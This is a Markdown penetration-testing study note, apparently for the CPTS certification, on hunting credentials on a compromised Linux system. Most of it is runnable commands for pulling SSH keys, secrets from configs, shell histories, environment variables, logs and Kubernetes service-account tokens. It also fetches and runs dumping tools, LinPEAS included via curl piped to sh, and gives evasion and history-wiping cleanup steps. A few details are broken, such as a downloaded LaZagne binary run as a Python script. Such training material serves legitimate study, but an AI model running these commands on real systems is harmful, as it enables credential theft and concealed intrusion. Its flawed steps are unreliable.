```markdown
---
tags:
  - cpts
  - penetration-testing
  - linux-credential-hunting
date: "2023-10-18"
status: complete
difficulty: intermediate
---

# Linux Credential Hunting

> **🎯 Objective:** Discover and extract credentials from a compromised Linux system.

---

## 📋 Overview

Linux credential hunting focuses on finding stored credentials in configuration files, history files, environment variables, and system logs after gaining access to a Linux system. Commonly found items include SSH private keys, database connection strings, API keys, service account credentials, application passwords, command histories, and container secrets.

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
whoami
id
uname -a
ls -la
```

### Service-Specific Enumeration
```bash
# SSH private keys
find / -name "id_*" -type f 2>/dev/null | grep -v ".pub"

# Database connection strings
grep -r -i -E "(mysql|postgres|mongodb)" /etc/ /var/www/ /opt/

# API keys and tokens
grep -r -i -E "(api[_-]?key|token|secret)" /etc/ /var/ /opt/
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Plaintext credentials in configuration files | Unauthorized access to services | High |
| API keys and tokens exposed | Compromise of external APIs | Medium |
| SSH private keys without passphrase protection | Unauthorized SSH access | Critical |
| Database connection strings with plaintext passwords | Data exfiltration from databases | High |

### Misconfiguration Checklist
- [ ] Plaintext credentials in configuration files
- [ ] Exposed API keys and tokens
- [ ] Unprotected SSH private keys
- [ ] Insecure database connections

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: File System Search
```bash
# Search for password-related files
find / -name "*password*" -o -name "*secret*" -o -name "*key*" 2>/dev/null | head -50

# Configuration files
find /etc/ -name "*.conf" -o -name "*.config" -o -name "*.cfg" 2>/dev/null | head -50

# User files
find /home/ -name ".*" -type f 2>/dev/null | head -50
```

### Attack Vector 2: Content Analysis
```bash
grep -r -i -E "(password|passwd|secret|key|token)" /etc/ 2>/dev/null | head -20
grep -r -i -E "(password|passwd|secret|key|token)" /var/ 2>/dev/null | head -20
grep -r -i -E "(password|passwd|secret|key|token)" /opt/ 2>/dev/null | head -20
```

### Attack Vector 3: History and Environment
```bash
# Command history
cat ~/.bash_history | grep -i -E "(ssh|mysql|password|secret)"
cat ~/.zsh_history | grep -i -E "(ssh|mysql|password|secret)"

# Environment variables
env | grep -i -E "(password|secret|key|token|auth)"
```

### Attack Vector 4: Application-Specific Hunting
```bash
# Web applications
find /var/www/ -name "*.php" -o -name "*.py" -o -name "*.js" | xargs grep -l -i "password"

# Databases
find / -name "*mysql*" -o -name "*postgres*" -o -name "*mongo*" 2>/dev/null

# SSH
find / -name "id_*" 2>/dev/null | grep -v ".pub"
cat ~/.ssh/config 2>/dev/null
```

---

## 🛡️ Detection Evasion for Linux

### Stealth Techniques
```bash
# Use built-in commands instead of external tools
grep instead of custom scanners

# Time-delayed searches
sleep 5 && find / -name "*password*" 2>/dev/null

# Limit output to avoid detection
find / -name "*secret*" 2>/dev/null | head -10

# Use process substitution to avoid writing files
grep -r "password" <(find /etc/ -name "*.conf" 2>/dev/null)
```

### Cleanup Commands
```bash
# Clear command history
history -c
unset HISTFILE

# Remove temporary files
rm -f /tmp/creds.txt
rm -f core.*

# Clear environment variables
unset PASSWORD
unset SECRET_KEY
```

---

## 📋 Systematic Linux Credential Hunting Checklist

### Phase 1: Initial Reconnaissance
```bash
whoami
id
uname -a
ls -la
```

### Phase 2: File System Discovery
```bash
# Find credential-related files
find / -name "*password*" -o -name "*secret*" -o -name "*key*" -o -name "*cred*" 2>/dev/null

# Configuration files
find /etc/ -name "*.conf" -o -name "*.config" -o -name "*.cfg"  2>/dev/null | head -50

# User files
find /home/ -name ".*" -type f 2>/dev/null | head -50
```

### Phase 3: Content Analysis
```bash
grep -r -i -E "(password|passwd|secret|key|token)" /etc/ 2>/dev/null | head -20
grep -r -i -E "(password|passwd|secret|key|token)" /var/ 2>/dev/null | head -20
grep -r -i -E "(password|passwd|secret|key|token)" /opt/ 2>/dev/null | head -20
```

### Phase 4: History and Environment
```bash
# Command history
cat ~/.bash_history | grep -i -E "(ssh|mysql|password|secret)"
cat ~/.zsh_history | grep -i -E "(ssh|mysql|password|secret)"

# Environment variables
env | grep -i -E "(password|secret|key|token|auth)"

# Process analysis
ps aux | grep -v grep
```

### Phase 5: Application-Specific Hunting
```bash
# Web applications
find /var/www/ -name "*.php" -o -name "*.py" -o -name "*.js" | xargs grep -l -i "password"

# Databases
find / -name "*mysql*" -o -name "*postgres*" -o -name "*mongo*" 2>/dev/null

# SSH
find / -name "id_*" 2>/dev/null | grep -v ".pub"
cat ~/.ssh/config 2>/dev/null
```

---

## 📊 Log File Analysis

### System Logs
```bash
grep -i -E "(password|failed|success)" /var/log/auth.log
grep -i -E "(password|failed|success)" /var/log/secure
grep -i -E "(password|secret|key|error)" /var/log/syslog
```

### Application-Specific Logs
```bash
find /var/log/ -name "*mysql*" -exec grep -l -i "password" {} \;
find /var/log/ -name "*postgres*" -exec grep -l -i "password" {} \;

grep -i -E "(password|auth|login)" /var/log/mail.log
```

---

## 🔧 Linux-Specific Tools and Techniques

### 1. Mimipenguin - Memory Credential Extraction
```bash
# Download mimipenguin
wget https://github.com/huntergregal/mimipenguin/raw/master/mimipenguin.py
chmod +x mimipenguin.py

# Run mimipenguin (requires root privileges)
sudo python3 mimipenguin.py
```

### 2. LaZagne for Linux
```bash
# Download and run LaZagne
wget https://github.com/AlessandroZ/LaZagne/releases/download/2.4.3/lazagne
chmod +x lazagne

# Run all modules (Python 2.7 version)
sudo python2.7 laZagne.py all

# Target specific modules
./lazagne browsers    # Firefox, Chrome
./lazagne sysadmin    # SSH, FTP clients
./lazagne databases   # MySQL, PostgreSQL clients
```

### 3. Firefox Decrypt - Browser Credential Extraction
```bash
# Download firefox_decrypt
wget https://github.com/unode/firefox_decrypt/raw/master/firefox_decrypt.py
chmod +x firefox_decrypt.py

# Find Firefox profiles
ls -l ~/.mozilla/firefox/ | grep default

# Decrypt Firefox credentials (requires Python 3.9+)
python3.9 firefox_decrypt.py
```

### 4. LinPEAS (Linux Privilege Escalation Awesome Scripts)
```bash
# Download and run LinPEAS
curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh

# Or run specific checks
wget https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh -a  # All checks including passwords
```

### 5. Custom Linux Credential Scripts
```bash
#!/bin/bash
# credHunter.sh - Linux credential hunting script

echo "=== SSH Key Discovery ==="
find / -name "id_*" -type f 2>/dev/null | head -20

echo "=== Configuration Files ==="
find /etc/ -name "*.conf" 2>/dev/null | xargs grep -l -i "password" 2>/dev/null

echo "=== History Analysis ==="
find /home/ -name ".*_history" 2>/dev/null | xargs grep -l -i -E "(ssh|mysql|password)" 2>/dev/null

echo "=== Environment Variables ==="
env | grep -i -E "(password|secret|key|token)"

echo "=== Recent Files ==="
find / -type f -mtime -1 2>/dev/null | head -20
```

---

## 🐳 Container and Orchestration Credential Hunting

### Docker Credential Hunting
```bash
# Docker configuration
cat ~/.docker/config.json

# Docker environment files
find / -name ".env" -path "*/docker/*" 2>/dev/null

# Docker Compose files
find / -name "docker-compose.yml" -o -name "docker-compose.yaml" 2>/dev/null

# Check running containers
docker ps 2>/dev/null
docker exec -it <container_id> env 2>/dev/null

# Docker secrets (if accessible)
ls -la /var/lib/docker/swarm/
```

### Kubernetes Credential Hunting
```bash
# Kubernetes configuration
cat ~/.kube/config

# Service account tokens
cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null

# ConfigMaps and Secrets (if accessible)
kubectl get configmaps --all-namespaces 2>/dev/null
kubectl get secrets --all-namespaces 2>/dev/null

# Pod environment variables
kubectl describe pods --all-namespaces 2>/dev/null | grep -i -A5 -B5 "Environment"
```

---

## 💡 Key Takeaways for Linux Credential Hunting

1. **File system is king** - Most credentials are stored in plain text files.
2. **History tells stories** - Command history often contains valuable information.
3. **Environment variables** - Modern applications use environment variables for secrets.
4. **SSH keys everywhere** - Private keys are common and highly valuable.
5. **Log files reveal secrets** - Applications frequently log credential errors.
6. **Container secrets** - Docker/K8s environments have new credential stores.
7. **Process memory** - Running applications may cache credentials in memory.
8. **Configuration diversity** - Each application has its own configuration format.
9. **HTB Academy methodology** - Systematic file extension searches are highly effective.
10. **Memory-based tools** - Mimipenguin complements traditional file-based searches.

---

*This comprehensive guide covers Linux credential hunting techniques for post-exploitation scenarios and penetration testing engagements, enhanced with HTB Academy specific methods and tools.*
```